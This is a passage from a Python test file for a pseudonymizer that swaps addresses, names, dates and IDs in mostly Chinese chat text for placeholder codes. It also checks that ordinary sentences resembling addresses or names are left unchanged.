    ("下周二约在和平门外大街 12 号 3 楼面谈", (), "下周二约在<地址1>面谈"),
    ("房东住惠新西街 5 号院", (), "房东住<地址1>"),
    ("在重庆民族路 188 号吃火锅", (), "在重庆<地址1>吃火锅"),
    ("他们搬去了万家丽中路 36 号", (), "他们搬去了<地址1>"),
    ("妹妹租在绿地家和公寓5号楼2108", (), "妹妹租在<地址1>"),
    ("地址写错了，应该是龙华东路 600 号", (), "地址写错了,应该是<地址1>"),
    ("厦门市思明区中山路 15 号", (), "厦门市<地址1>"),
    ("打车到德胜门外大街 83 号", (), "打车到<地址1>"),
    ("请在与湖路 3 号门口等我", (), "请在<地址1>门口等我"),
    ("上海新闸路 831 号 12 楼", (), "上海<地址1>"),
    ("他把伞忘在见山书院路 9 号了", (), "他把伞忘在<地址1>了"),
    ("大连中山路 572 号", (), "大连<地址1>"),
    # 数字两边有没有空格都一样；小区名加楼号就算
    ("枫林花园 3 幢 2 单元 501 室", (), "<地址1>"),
    ("枫林花园3幢2单元501室", (), "<地址1>"),
    ("他住听雨苑 12 栋 301", (), "他住<地址1>"),
    ("他住听雨苑12栋301", (), "他住<地址1>"),
    ("枫林花园 3 幢停电", (), "<地址1>停电"),
    ("枫林花园3幢停电", (), "<地址1>停电"),
    ("到云栖家园 5 号楼拿", (), "到<地址1>拿"),
    ("到云栖家园5号楼拿", (), "到<地址1>拿"),
    ("星河公寓 A 座 1802", (), "<地址1>"),
    ("星河公寓A座1802", (), "<地址1>"),
    ("寄到杭州市余杭区翡翠新村 8 幢", (), "寄到杭州市<地址1>"),
    ("张薇 3 幢 2 单元 501 室", (("人物", "张薇"),), "<人物1> <地址1>"),
    ("地址 3 幢 2 单元 501 室", (), "地址 <地址1>"),
    ("钥匙放在碧水湾花园 6 幢 1 单元 203 室", (), "钥匙放在<地址1>"),
    ("钥匙放在碧水湾花园6幢1单元203室", (), "钥匙放在<地址1>"),
    ("搬去竹韵苑 9 栋 1104 了", (), "搬去<地址1> 了"),
    ("搬去竹韵苑9栋1104了", (), "搬去<地址1>了"),
    ("海棠公寓 C 座 806 漏水", (), "<地址1> 漏水"),
    ("海棠公寓C座806漏水", (), "<地址1>漏水"),
    ("送到滨河家园 11 号楼门口", (), "送到<地址1>门口"),
    ("送到滨河家园11号楼门口", (), "送到<地址1>门口"),
    ("她住紫藤新村 4 幢", (), "她住<地址1>"),
    ("她住紫藤新村4幢", (), "她住<地址1>"),
    ("杭州翠柳苑二期 5 幢招租", (), "杭州<地址1>招租"),
    ("杭州翠柳苑二期5幢招租", (), "杭州<地址1>招租"),
    ("备用钥匙在梧桐苑 2 幢 3 单元 1506", (), "备用钥匙在<地址1>"),
    ("备用钥匙在梧桐苑2幢3单元1506", (), "备用钥匙在<地址1>"),
    ("银杏嘉园 22 号楼电梯坏了", (), "<地址1>电梯坏了"),
    ("银杏嘉园22号楼电梯坏了", (), "<地址1>电梯坏了"),
    ("蓝湾公馆 D 座 2703 室", (), "<地址1>"),
    ("蓝湾公馆D座2703室", (), "<地址1>"),
    ("寄到南京市建邺区云锦新村 16 栋", (), "寄到南京市<地址1>"),
    ("寄到南京市建邺区云锦新村16栋", (), "寄到南京市<地址1>"),
    ("去听雨轩公寓 B 座 1103 取", (), "去<地址1> 取"),
    ("去听雨轩公寓B座1103取", (), "去<地址1>取"),
    ("快递柜在金桂苑 13 幢旁边", (), "快递柜在<地址1>旁边"),
    ("快递柜在金桂苑13幢旁边", (), "快递柜在<地址1>旁边"),
    ("岳父家：丽景花园东区 21 栋 3 单元 702", (), "岳父家:<地址1>"),
    ("岳父家：丽景花园东区21栋3单元702", (), "岳父家:<地址1>"),
    ("物业通知清河新城 9 号楼停水", (), "物业通知<地址1>停水"),
    ("物业通知清河新城9号楼停水", (), "物业通知<地址1>停水"),
    ("定金交在蓝天家园 1 幢 4 单元 1702 室", (), "定金交在<地址1>"),
    ("定金交在蓝天家园1幢4单元1702室", (), "定金交在<地址1>"),
])
def test_cities_labels_dates_and_whole_place_names(text, entities, out):
    """第一遍列的和规则认的（第 18 轮，例子是编的）：最后一查以后也是这个样子，换得回原文。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, entities)
    got = p.final_check(p.apply(text))
    assert got == out and key(CODE_RE.sub(lambda m: p.book.value(m.group()), got)) == key(text)


@pytest.mark.parametrize("text, items, out", [
    # 省市留在外面，路名、楼名里带城市名的不算城市
    ("送到上海市徐汇区漕溪北路 45 弄 6 号科汇大楼", (("地址", "上海市<地址1>科汇大楼"),), "送到上海市<地址2>"),
    ("寄 Oakfield House, 12 Birch Lane, Leeds, LS6 2AB", (("地址", "Oakfield House, <地址1>, Leeds, <邮编1>"),), "寄 <地址2>, Leeds, <邮编1>"),
    ("寄到杭州市文三路 90 号", (("地址", "杭州市<地址1>"),), "寄到杭州市<地址1>"),
    ("约在杭州西溪里碰头", (("地点", "杭州西溪里"),), "约在杭州<地点1>碰头"),
    ("寄到苏州市姑苏区平江路 58 号临街铺面", (("地址", "苏州市<地址1>临街铺面"),), "寄到苏州市<地址2>"),
    ("Send to The Old Mill, 4 Canal Row, Bristol, BS1 6XN", (("地址", "The Old Mill, <地址1>, Bristol, <邮编1>"),), "Send to <地址2>, Bristol, <邮编1>"),
    ("寄到宁波市江厦街 26 号东方商务 5 楼", (("地址", "宁波市<地址1>东方商务 5 楼"),), "寄到宁波市<地址2>"),
    # 日期、时间、金额列了也不换
    ("再看：2026 年 11 月 30 日扣 980.00", (("号码", "2026 年 11 月 30 日"), ("号码", "980.00")), "再看:2026 年 11 月 30 日扣 980.00"),
    # 号码前面的说明留在外面；说明里夹着名字的整个换；很短的号码只换真当号码用的那几处
    ("预约号 88-31-Q，预约号 88-31-Q 作废", (("号码", "预约号 88-31-Q"),), "预约号 <编号1>,预约号 <编号1> 作废"),
    ("座位号 7C 靠窗，7C 航站楼", (("号码", "座位号 7C"),), "座位号 <号码1> 靠窗,7C 航站楼"),
    ("表号 0093-A，抄表 93 度", (("号码", "表号 0093-A"),), "表号 <号码1>,抄表 93 度"),
    ("抽签号 33，33 床有人", (("号码", "抽签号 33"),), "抽签号 <号码1>,33 床有人"),
])
def test_second_look_leaves_cities_and_labels_outside(text, items, out):
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    got = p.scan(p.final_check(p.apply(text)), items)
    assert got == out and key(CODE_RE.sub(lambda m: p.book.value(m.group()), got)) == key(text)


# 像地址、像号码的普通句子（第 18 轮）：不换
ORDINARY = """隔壁小区 5 号楼停水
我们小区3幢在装电梯
学生公寓 5 号楼今天断网
这个小区 12 栋都没电梯
老小区 3 栋楼要加装电梯
新小区 8 幢刚封顶
青年公寓 3 栋正在招租
小区 3 幢楼下有快递柜
公园 3 号门进
花园里种了 12 棵树
买了 3 套公寓 5 年了
家园 3 期还没开盘
桌号 12，来了 12 个人
12 点在公司楼下等
路上堵了 20 分钟
走路 10 分钟就到
这条路 88 号线也经过
高速公路 12 号出口
街道 3 号通知
大家 5 号楼前集合
一共 3 幢，每幢 2 单元
会议室在 3 楼 305
去北京出差，上海的同事也来
南京和杭州都下雨
London and Manchester are both rainy
12 people from Leeds came
学校 2 号楼在翻新
医院 3 号楼 5 层是儿科
园区 5 号楼有食堂
宿舍 6 栋楼长换人了
单身公寓 2 栋对外出租
别墅 3 栋一起卖
昨天 5 号楼跳闸了
住宅小区 20 栋高层
城市花园多了很多
他在路 3 号会场
第 3 号楼梯口
看了 3 座花园
大小花园 5 座
安置小区 8 幢抽签
物业说这个小区 9 幢要换水管
公寓 2 栋的热水器都坏了
花园 3 号门关了
新建小区 6 栋封顶
学校宿舍 4 号楼没网
周边小区 30 栋楼外墙翻新
住宿区 5 栋楼下有超市
商场 2 号楼在搞活动
科技大厦 12 层有个展
广场 5 点有表演
坐 12 路到终点
走了 3 条街 5 个路口
这条街 20 号开始封路
地铁 2 号线换 10 号线
高铁 3 号车厢 12 排
12 月 5 号 12 点见
三号楼楼下的咖啡不错
桌上有 12 个苹果，号码牌在前台
他排第 12，我排第 15
房间 12 平米
卡 12 张，票 3 张
南京路和北京路都堵
重庆火锅店开到上海了
我从 Manchester 去 Leeds 玩两天
London office moved in 2019
Meet at 12, table for 4
Room for 12 people
Unit 3 is due on Monday
学了 20 分钟单词
他在公寓楼下等了 30 分钟
家园建设花了 200 万
和平年代
从化荔枝很甜
A 座和 B 座都要检修
1 号楼到 3 号楼停水
小区里 5 幢、6 幢、7 幢停电
第 8 幢今天封顶
花城 3 日游
新城 8 路公交
大厦 1 楼有星巴克
写字楼 3 号楼在装修
楼盘一期 8 栋已经售罄
公寓 4 层以上可以看江
花园里 3 号桌有人了
这几个小区 15 栋楼都装了电梯
医院 1 号楼 2 楼抽血
我们公寓 6 栋没有热水
那条巷 3 号有家面馆
我把 3 号楼和 5 号楼搞混了
南京人爱吃鸭子
在成都路边摊吃串
上海路况很差
北京时间 12 点
杭州湾大桥 36 公里
广州塔 108 层
坐 5 路 3 站就到
马路 5 米宽
街道 12 点开始铲雪
胡同里有 3 家咖啡馆
3 弄堂里
考了第 7 名，7 号放假
号称 12 项功能
单 12 月就下了 30 单
房 12 万，车 30 万
座位 12 排都满了
表 3 和表 4 的数据对不上
code 12 lines a day
my order has 3 items
Table 2 shows the results
Seats 40 people
Manchester United beat Leeds
Bath towels are on sale
Cambridge English test
12 Days of Christmas
广场舞 8 点结束
公馆 2 日游
隔壁公寓 2 号楼在刷外墙
学校公寓 7 栋在招宿管
有的小区 3 栋就一个电梯
对面小区 10 幢正在装修
我想买公寓 2 栋
大学城宿舍 8 栋断水
路 12 号以后就通了
走到街 3 号出口
一条小巷 3 号人家
酒店公寓 A 座有健身房
商务大厦 B 座正在招商
整个花园 5 栋楼都刷了
花园小区 12 栋楼都有电梯""".splitlines()


@pytest.mark.parametrize("text", ORDINARY)
def test_ordinary_sentences_are_left_alone(text):
    assert code(text) == normalize(text)


# 认得的人只写了一部分（第 19 轮）：只写名、对得上的只有一个人的用他的代号；只写姓、几个人同名的另给一个，换回原来的写法
KNOWN = Dictionary([("你", ["江知夏", "Jiang Zhixia"]), *(("人物", [x]) for x in ("陈桂芳", "Sarah Whitfield", "刘建国", "Will Turner", "黄磊", "周子涵", "吴子涵"))])


@pytest.mark.parametrize("text, out", [
    ("Hi Zhixia, your order is ready", "Hi 你, your order is ready"),
    ("Dear Mr Jiang", "Dear Mr <姓名1>"),
    ("Zhixia's parcel was left next door", "你's parcel was left next door"),
    ("知夏，你的快递到了", "你,你的快递到了"),
    ("桂芳说周五来", "<人物1>说周五来"),
    ("桂芳姐，汤好了", "<人物1>姐,汤好了"),
    ("陈阿姨来过", "<姓名1>来过"),
    ("小黄和老刘都到了", "<姓名1>和<姓名2>都到了"),
    ("刘总下午到", "<姓名1>下午到"),
    ("Dr Whitfield will see you now", "Dr <姓名1> will see you now"),
    ("S. Whitfield signed it", "<姓名1> signed it"),
    ("Sarah said yes", "<人物1> said yes"),
    ("Hi Lei", "Hi <人物1>"),
    ("建国，你到了吗", "<人物1>,你到了吗"),
    ("祝好\n建国", "祝好\n<人物1>"),
    ("和子涵约好了", "和<姓名1>约好了"),
    ("李桂芳是另一个人", "<人物1>是另一个人"),
    ("Sarah Jones is someone else", "<人物1> is someone else"),
    ("mingzhou88 和 guifang_c", "mingzhou88 和 <账号1>"),
    ("Whitfield, Sarah", "<人物1>"),
    ("WHITFIELD Sarah J.", "<人物1>"),
    ("whitfield/sarah", "<人物1>"),
    ("Sarah J. Whitfield", "<人物1>"),
    ("Whitfield, S.", "<姓名1>"),
    ("黄叔叔说周六来", "<姓名1>说周六来"),
    ("黄叔，钥匙在门口", "<姓名1>,钥匙在门口"),
    ("刘总监批了", "<姓名1>批了"),
])
def test_known_people_by_part_of_their_name(text, out):
    p = Pseudonymizer(Codebook(), KNOWN, 1)
    assert p.apply(text) == out and p.final_check(out) == out and p.caught == []


@pytest.mark.parametrize("text", [
    "建国七十周年的展览",
    "I will call you in May",
    "小黄鱼降价了",
    "桂花和芳香剂",
    "这张总图要改",
    "lei 是货币单位",
    "老师傅带徒弟",
    "陈列室今天关门",
    "江阿姆斯特丹",
    "The turner, will he come?",
    "love, will and mercy",
    "I love May x",
    "黄叶和叔叔",
    "Best will win",
])
def test_ordinary_words_like_known_names_are_left_alone(text):
    p = Pseudonymizer(Codebook(), KNOWN, 1)
    assert p.final_check(p.apply(text)) == normalize(text)


# 标签说了是人名、生日的：不认得的也换；标签后面又是标签的、别的日期不换
@pytest.mark.parametrize("text, out", [
    ("「基本信息 / 姓（拼音）」填「ZHOU」（你说的「姓周」）", "「基本信息 / 姓(拼音)」填「<姓名1>」(你说的「姓周」)"),
    ("「基本信息 / 名（拼音）」填「QINGHE」，「性别」填「女」", "「基本信息 / 名(拼音)」填「<姓名1>」,「性别」填「女」"),
    ("「Emergency contact / Surname」填「Pritchard」；先填过「Prichard」", "「Emergency contact / Surname」填「<姓名1>」;先填过「<姓名2>」"),
    ("First name: Gwen  Last name: Pritchard", "First name: <姓名1>  Last name: <姓名2>"),
    ("Surname\nPritchard\nGiven names\nGwen Elin", "Surname\n<姓名1>\nGiven names\n<姓名2>"),
    ("First name\nLast name\nDate of birth", "First name\nLast name\nDate of birth"),
    ("姓名：周清和", "姓名:<人物1>"),
    ("姓名\n周清和\n性别\n女", "姓名\n<人物1>\n性别\n女"),
    ("母亲姓名：周清和，职业：教师", "母亲姓名:<人物1>,职业:教师"),
    ("紧急联系人：周清和（同事）", "紧急联系人:<人物1>(同事)"),
    ("紧急联系人填的是周清和，姓（拼音）填了 ZHOU", "紧急联系人填的是<人物1>,姓(拼音)填了 <姓名1>"),
    ("Emergency contact: Gwen Pritchard", "Emergency contact: <人物1>"),
    ("Guarantor name: Piotr Nowak", "Guarantor name: <人物1>"),
    ("Referee 2: Dagmar Holt", "Referee 2: <人物1>"),
    ("「About you / Witness」填「Ivan Petrov」", "「About you / Witness」填「<人物1>」"),
    ("Employee\nLeila Haddad\nStart date", "Employee\n<人物1>\nStart date"),
    ("介绍人：周清和", "介绍人:<人物1>"),
    ("Passenger\nSeat\nMeal", "Passenger\nSeat\nMeal"),
    ("Sponsor: TBC", "Sponsor: TBC"),
    ("房东：已同意", "房东:已同意"),
    ("Company name: Northgate Tools", "Company name: Northgate Tools"),
    ("姓名是必填项，名字写错了可以改", "姓名是必填项,名字写错了可以改"),
    ("First name 填错了", "First name 填错了"),
    ("「出生日期」填「1971-11-30」", "「出生日期」填「<日期1>」"),
    ("Date of birth: 30/11/1971, issued 30/11/2021", "Date of birth: <日期1>, issued 30/11/2021"),
    ("DOB\n30 Nov 1971", "DOB\n<日期1>"),
    ("生日：11 月 30 日，11 月 30 日要开会", "生日:<生日1>,11 月 30 日要开会"),
    ("生日是周六，出生日期是必填项", "生日是周六,出生日期是必填项"),
    ("1971年11月30日出生", "<日期1>出生"),
])
def test_labelled_names_and_birthdays(text, out):
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert p.apply(text) == out and p.final_check(out) == out
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), out) == normalize(text)


def test_a_labelled_full_name_is_found_elsewhere_too():
    """标签认出的整名，别处再出现也换（最后一查）；拆开的姓、名只在标签后面换。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    got = p.final_check(p.apply("Full name 填「Gwen Pritchard」，Surname 填「MAY」，后来 Gwen Pritchard 说 MAY 有空"))
    assert got == "Full name 填「<人物1>」,Surname 填「<姓名1>」,后来 <人物1> 说 MAY 有空"


def test_short_numbers_across_turns():
    """很短的号码记在对照表里：下一轮的历史里照样只换真当号码用的那几处；别的对话里的也是。"""
    book = Codebook()
    Pseudonymizer(book, Dictionary(), 1, [("号码", "桌号 12"), ("单号", "取餐号 A07")]).apply("桌号 12，取餐号 A07")
    p = Pseudonymizer(Codebook(book.codes), Dictionary(), 2)
    assert p.apply("桌号 12 点了 12 个菜，12 点上齐，2026-12-12，取餐号 A07") == "桌号 <号码1> 点了 12 个菜,12 点上齐,2026-12-12,取餐号 <单号1>"
    assert p.apply("12 月 3 号 12 点，12 号桌") == "12 月 3 号 12 点,12 号桌"
    q = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert q.final_check("桌号 12，来了 12 个人", [("号码", "12"), ("号码", "2026-12-20")]) == "桌号 <号码1>,来了 12 个人"


def test_remembered_dates_and_dictionary_addresses_stay_whole():
    """记住的事里的日期照换；词典里写了的地址照词典的写法整个换，不拆出城市。"""
    d = Dictionary([("地址", ["上海市徐汇区漕溪北路 45 弄"])])
    p = Pseudonymizer(Codebook(), d, 1, [("地址", "上海市徐汇区漕溪北路 45 弄")], memory=[("号码", "1990-03-05"), ("地址", "杭州市文三路 90 号")])
    assert p.apply("生日 1990-03-05，住上海市徐汇区漕溪北路 45 弄，以前在杭州市文三路 90 号") == "生日 <号码1>,住<地址1>,以前在杭州市<地址2>"


def test_second_look_keeps_kept_names():
    """再看一遍也照「不换」：整个相等的才留着；列出来的名字是它的一截、它是一个更长的名字的一截，都照换。"""
    d = Dictionary(keep=["Harbour Lane Coffee Roasters", "阳光", "青松书店"])
    p = Pseudonymizer(Codebook(), d, 1)
    text = "在 Harbour Lane Coffee Roasters 等你，Harbour Lane Coffee 的券；阳光诊所，阳光很好"
    assert p.scan(text, [("公司", "Harbour Lane Coffee"), ("机构", "阳光诊所"), ("人物", "阳光")]) == \
        "在 <公司1> Roasters 等你,<公司1> 的券;<机构1>,阳光很好"
    # 夹着代号的地址：把「不换」里的词整个包在里面的照换，只碰着它一截的不动
    p = Pseudonymizer(Codebook(), d, 1)
    out = p.apply("文三路 90 号青松书店楼上")
    assert out == "<地址1>青松书店楼上"
    assert p.scan(out, [("地址", "<地址1>青松")]) == out
    assert p.scan(out, [("地址", "<地址1>青松书店楼上")]) == "<地址2>"


def test_listed_place_inside_a_longer_name_goes_with_the_name():
    """列的地点是一个更长的公司名的一部分：照旧长的先（整个公司名换掉，不只换掉里面的地名）。"""
    items = [("地点", "Burton Road"), ("公司", "Burton Road Dental 12 号楼店")]
    assert Pseudonymizer(Codebook(), Dictionary(), 1, items).apply("约了 Burton Road Dental 12 号楼店") == "约了 <公司1>"
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert p.scan("Kwik Fit Didsbury 的发票", [("地点", "Didsbury"), ("公司", "Kwik Fit Didsbury")]) == "<公司1> 的发票"


def test_kept_word_inside_a_private_name():
    """「不换」里的词是一个更长的名字、门牌、区县的一部分：长的照换，不许只露半截（程序会自己往「不换」里写，第 17 轮）。"""
    d = Dictionary([("机构", ["阳光诊所"])], keep=["阳光", "西湖", "Victoria"], pending=["阳光计划"])
    p = Pseudonymizer(Codebook(), d, 1, [("人物", "阳光宇")], seen=["Victoria 读书会"])
    out = p.apply("周五去阳光诊所，阳光宇也去，阳光很好；西湖区文三路 90 号，西湖边，阳光计划，Victoria 读书会，Victoria 站")
    assert out == ("周五去<机构1>,<人物1>也去,阳光很好;<地址1>,西湖边,<其他1>,Victoria 读书会,Victoria 站")
    assert p.final_check(out).endswith("<其他1>,<其他2>,Victoria 站")
    assert [c["code"] for c in p.book.codes] == ["<地址1>", "<机构1>", "<人物1>", "<其他1>", "<其他2>"]   # 没有多编的号


@pytest.mark.parametrize("text, line", [
    ("- 张五\n# 词典\n", 1),                         # 第一个节之前的条目
    ("# 词典\n\n## 人物\n\n张五\n", 5),              # 不是列表行
    ("## 人物\n- [ ] 张五\n", 2),                    # 待办的勾选框
    ("## 人物\n### 同事\n", 2),
    ("## 人物\n-周九\n", 2),
])
def test_dictionary_is_strict(tmp_path, text, line):
    path = tmp_path / "词典.md"
    path.write_text(text)
    with pytest.raises(DictionaryError, match=f"第 {line} 行"):
        Dictionary.load(path)


def test_dictionary_must_exist(tmp_path):
    with pytest.raises(FileNotFoundError):
        Dictionary.load(tmp_path / "没有.md")


# ───────────── 照抄检测 ─────────────

def test_copy_detection():
    src = "[1] 12-08 13:00 屏幕｜微信｜张三：" + "这是一段很长的聊天记录，里面说了很多事情，" * 20
    assert copied(["12 月 8 日 13 点，张三在微信里说了合同的事。"], src) < 30
    assert copied(["这是一段很长的聊天记录，里面说了很多事情，" * 8], src) >= COPY_CHARS
    # 改写的问题：他原话里有的不算，只数他原话里没有的那部分
    pasted, extra = "这是一段很长的聊天记录，里面说了很多事情，" * 8, "另一段只在屏幕上出现过的话，" * 10
    src2 = src + extra
    assert copied([f"「{pasted}」是什么意思？"], src2, pasted + "\n是什么意思？") == 0
    assert copied([f"「{pasted}」是什么意思？{extra}"], src2, pasted) == len(extra)
    assert copied([f"{pasted[:60]}{extra}"], src2, pasted[:60]) == len(extra)
    assert copied([f"「{pasted}」是什么意思？"], src2, "群里说了什么？") >= COPY_CHARS


# ───────────── 词典里有的名字换了写法（第 26 轮）：不漏，也不换一截露一截 ─────────────

HALF = Dictionary([
    ("你", ["张明远"]),
    ("人物", ["林晓棠", "糖糖"]), ("人物", ["Priya Nair"]), ("人物", ["欧阳娜娜"]), ("人物", ["Tom Whitcombe"]), ("人物", ["沈一帆"]),
    ("人物", ["Wojtek Nowak"]), ("人物", ["Marta Kowalczyk"]),
    ("公司", ["青梧科技有限公司"]), ("公司", ["Fernhill Capital LLP"]), ("机构", ["宁湖小学"]), ("机构", ["Hazelbrook Surgery"]),
    ("公司", ["明德装饰"]), ("机构", ["Ashgrove Running Club"]), ("公司", ["Brightwave"]), ("机构", ["蓝湖诊所"]),
    ("地点", ["青山湖街道"]), ("地点", ["Albion Street"]), ("地点", ["Roundhay Park"]), ("地点", ["晨曦花园"]), ("地点", ["Larkfield"]),
    ("地点", ["枫林湾"]),
    ("项目", ["灰雁项目"]), ("项目", ["Project Kestrel"]), ("项目", ["白鹭计划"]), ("项目", ["Bluefin"]), ("项目", ["星图"]),
])


def half(text: str, dictionary: Dictionary = HALF) -> str:
    p = Pseudonymizer(Codebook(), dictionary, 1)
    return p.final_check(p.apply(text))


def exposed(out: str, part: str) -> bool:
    """代号以外还露着 part（大小写、繁简、全角半角、标点都不算；空白和代号隔开的每一段里找）。"""
    return any(key(part) in key(x) for x in re.split(r"\s+", CODE_RE.sub(" ", out)))


HALF_CODED = {
    "简称和全称": [
        ("青梧科技的offer到了", "青梧"), ("青梧那边周五回复", "青梧"), ("青梧科技（杭州）有限公司发来合同", "青梧"),
        ("Fernhill Capital sent the term sheet", "Fernhill Capital"), ("Fernhill wants a call", "Fernhill"),
        ("Fernhill Capital Partners LLP", "Fernhill Capital Partners"), ("灰雁的PRD", "灰雁"), ("灰雁计划延期", "灰雁"),
        ("白鹭项目上线", "白鹭"), ("meet at Roundhay on Sunday", "Roundhay"), ("Ashgrove RC 的群", "Ashgrove"), ("Ashgrove 跑团", "Ashgrove"),
        ("晓棠说她晚点到", "晓棠"), ("Nair 回邮件了", "Nair"), ("Whitcombe 一家", "Whitcombe"), ("宁湖的家长会", "宁湖"),
        ("Brightwave Technologies 面试", "Brightwave Technologies"), ("明德的报价", "明德"), ("晨曦小区门口", "晨曦"), ("Kestrel project review", "Kestrel"),
    ],
    "带不带尾巴": [
        ("宁湖小学校门口", "宁湖"), ("明德装饰工程有限公司", "明德装饰工程"), ("Hazelbrook Medical Centre", "Hazelbrook Medical"),
        ("Larkfield Primary School", "Larkfield Primary"), ("Larkfield Road", "Larkfield"), ("蓝湖口腔诊所", "蓝湖口腔"), ("蓝湖牙科", "蓝湖"),
        ("青山湖街道社区卫生服务中心", "青山湖"), ("枫林湾二期", "枫林湾"), ("Brightwave Group", "Brightwave Group"), ("灰雁项目组", "灰雁"),
        ("星图计划", "星图"), ("Albion Road", "Albion"), ("Ashgrove Runners", "Ashgrove"),
    ],
    "空格和换行": [
        ("林 晓棠", "林晓棠"), ("林\n晓棠来了", "林晓棠"), ("青梧 科技", "青梧"), ("Fernhill\nCapital", "Fernhill Capital"), ("Priya\nNair", "Priya Nair"),
        ("宁 湖小学", "宁湖"), ("灰 雁 项 目", "灰雁"), ("Albion\nStreet", "Albion"), ("沈 一 帆", "沈一帆"), ("欧阳 娜娜", "欧阳娜娜"),
        ("Tom\nWhitcombe", "Whitcombe"), ("Ashgrove\nRunning Club", "Ashgrove"),
    ],
    "全角半角": [
        ("Ｆｅｒｎｈｉｌｌ　Ｃａｐｉｔａｌ", "Fernhill Capital"), ("ＫＥＳＴＲＥＬ", "Kestrel"), ("Ｐｒｉｙａ　Ｎａｉｒ", "Priya Nair"),
        ("ＢＲＩＧＨＴＷＡＶＥ", "Brightwave"), ("Ｈａｚｅｌｂｒｏｏｋ", "Hazelbrook"), ("Ａｌｂｉｏｎ　Ｓｔｒｅｅｔ", "Albion"),
        ("Ｌａｒｋｆｉｅｌｄ", "Larkfield"), ("Ｂｌｕｅｆｉｎ", "Bluefin"), ("Ｗｏｊｔｅｋ", "Wojtek"), ("青梧科技（杭州）", "青梧"),
    ],
    "繁简": [
        ("林曉棠", "晓棠"), ("寧湖小學", "宁湖"), ("白鷺計劃", "白鹭"), ("明德裝飾", "明德"), ("藍湖診所", "蓝湖"), ("晨曦花園", "晨曦"),
        ("楓林灣", "枫林湾"), ("歐陽娜娜", "娜娜"), ("灰雁項目", "灰雁"), ("星圖", "星图"),
    ],
    "拼音和英文名": [
        ("Lin Xiaotang", "Xiaotang"), ("Xiaotang Lin", "Xiaotang"), ("Shen Yifan", "Yifan"), ("Ouyang Nana", "Ouyang"),
        ("MINGYUAN ZHANG", "Mingyuan"), ("Ninghu Primary School", "Ninghu"), ("Qingwu Technology", "Qingwu"), ("Qingwu Keji", "Qingwu"),
        ("Qingshanhu Jiedao", "Qingshanhu"), ("Huiyan project", "Huiyan"), ("Bailu plan", "Bailu"), ("Chenxi Garden", "Chenxi"),
        ("Lanhu Clinic", "Lanhu"), ("Mingde Decoration", "Mingde"),
    ],
    "前后连着别的名字": [
        ("林晓棠沈一帆", "晓棠"), ("青梧科技宁湖小学", "宁湖"), ("Priya NairTom Whitcombe", "Nair"), ("Priya NairTom Whitcombe", "Whitcombe"),
        ("张明远林晓棠", "晓棠"), ("Fernhill CapitalBrightwave", "Brightwave"), ("灰雁项目白鹭计划", "白鹭"), ("Albion StreetLarkfield", "Larkfield"),
        ("Albion StreetLarkfield", "Albion"), ("@Priya Nair@Wojtek Nowak", "Nowak"), ("Marta KowalczykWojtek", "Kowalczyk"),
        ("Marta KowalczykWojtek", "Wojtek"),
    ],
    "所有格": [
        ("Fernhill's offer", "Fernhill"), ("Priya's laptop", "Priya"), ("Kestrel's roadmap", "Kestrel"), ("Tom Whitcombe's car", "Whitcombe"),
        ("Albion Street's bakery", "Albion"), ("Priya Nair’s email", "Nair"), ("Brightwave's CEO", "Brightwave"), ("Nair's reply", "Nair"),
        ("Whitcombe's dog", "Whitcombe"), ("Roundhay Park's cafe", "Roundhay"), ("Ashgrove's coach", "Ashgrove"),
    ],
    "复数": [
        ("the Whitcombes are coming", "Whitcombe"), ("the Nairs invited us", "Nair"), ("two Fernhill funds", "Fernhill"),
        ("all the Kestrels sprints", "Kestrel"), ("Brightwaves new office", "Brightwave"), ("the Nowaks next door", "Nowak"),
        ("the Kowalczyks", "Kowalczyk"), ("Bluefins milestones", "Bluefin"), ("both Hazelbrooks", "Hazelbrook"), ("the Larkfields", "Larkfield"),
    ],
    "中间夹着标点": [
        ("林·晓棠", "晓棠"), ("林-晓棠", "晓棠"), ("Fernhill-Capital", "Capital"), ("Priya-Nair", "Nair"), ("P. Nair", "Nair"),
        ("Nair, Priya", "Priya"), ("青梧·科技", "青梧"), ("宁湖-小学", "宁湖"), ("Hazel-brook", "Hazel-brook"), ("Blue-fin", "Blue-fin"),
        ("灰雁/项目", "灰雁"), ("Project-Kestrel", "Kestrel"), ("“林晓棠”", "晓棠"), ("《白鹭计划》", "白鹭"),
    ],
}

HALF_KEPT = {
    "简称和全称": ["科技有限公司的人都来了", "Capital One 的信用卡", "capital city of France", "Project manager 的会", "High Street 的超市",
              "Hyde Park 散步", "小学同学聚会", "这个项目要延期", "周会的计划", "跑团周日集合", "Running Club 的规定", "Street Fighter"],
    "带不带尾巴": ["青湖小学的家长会", "华德装饰的报价", "Hazel Grove 的房子", "Larkhill Road", "红湖诊所", "Brightside Group", "灰鹤项目",
              "白鹤计划", "晨光花园", "枫叶湾小区"],
    "空格和换行": ["树林\n晓得了", "青\n梧桐", "Fern hills walk", "宁\n波", "灰\n色", "Round\nhay bales", "Hazel\nnuts", "一 帆 风 顺",
              "明 天 装 饰", "a bright wave of heat"],
    "全角半角": ["ＳＴＲＥＥＴ", "ＰＡＲＫ", "ＣＡＰＩＴＡＬ", "ＢＲＩＧＨＴ", "ＢＬＵＥ", "ＬＡＲＫ", "ＨＡＺＥＬ", "ＮＡＩＲＯＢＩ", "ＲＯＵＮＤ", "ＴＯＭＯＲＲＯＷ"],
    "繁简": ["曉得了", "寧波", "白鷺洲", "藍色的湖", "花園裡", "楓葉", "一帆風順", "項目經理", "湖濱", "明天裝飾"],
    "拼音和英文名": ["Lin Yutang", "Linxi", "Xiaotong", "Yifang", "Nanaimo", "Ming dynasty", "Ninghai", "Qingdao", "Huiyang", "Bailey",
                "Chenxing", "Lanzhou"],
    "前后连着别的名字": ["林晓得了", "沈一", "Tomorrow", "Nairobi", "Bluefinch", "Fernhillside", "Kestrelwood", "Albionic", "Larkfielder",
                  "Brightwaver"],
    "所有格": ["Street's end", "Park's opening hours", "Capital's dome", "Brighton's pier", "Blue's Clues", "Lark's song", "Hazel's story",
            "Round's end", "Project's scope", "Nairobi's traffic"],
    "复数": ["the Toms of the world", "two parks", "streets of London", "capitals of Europe", "larks singing", "hazelnuts", "nairas", "the Smiths",
           "kestrels hovering over the field", "bluefins"],
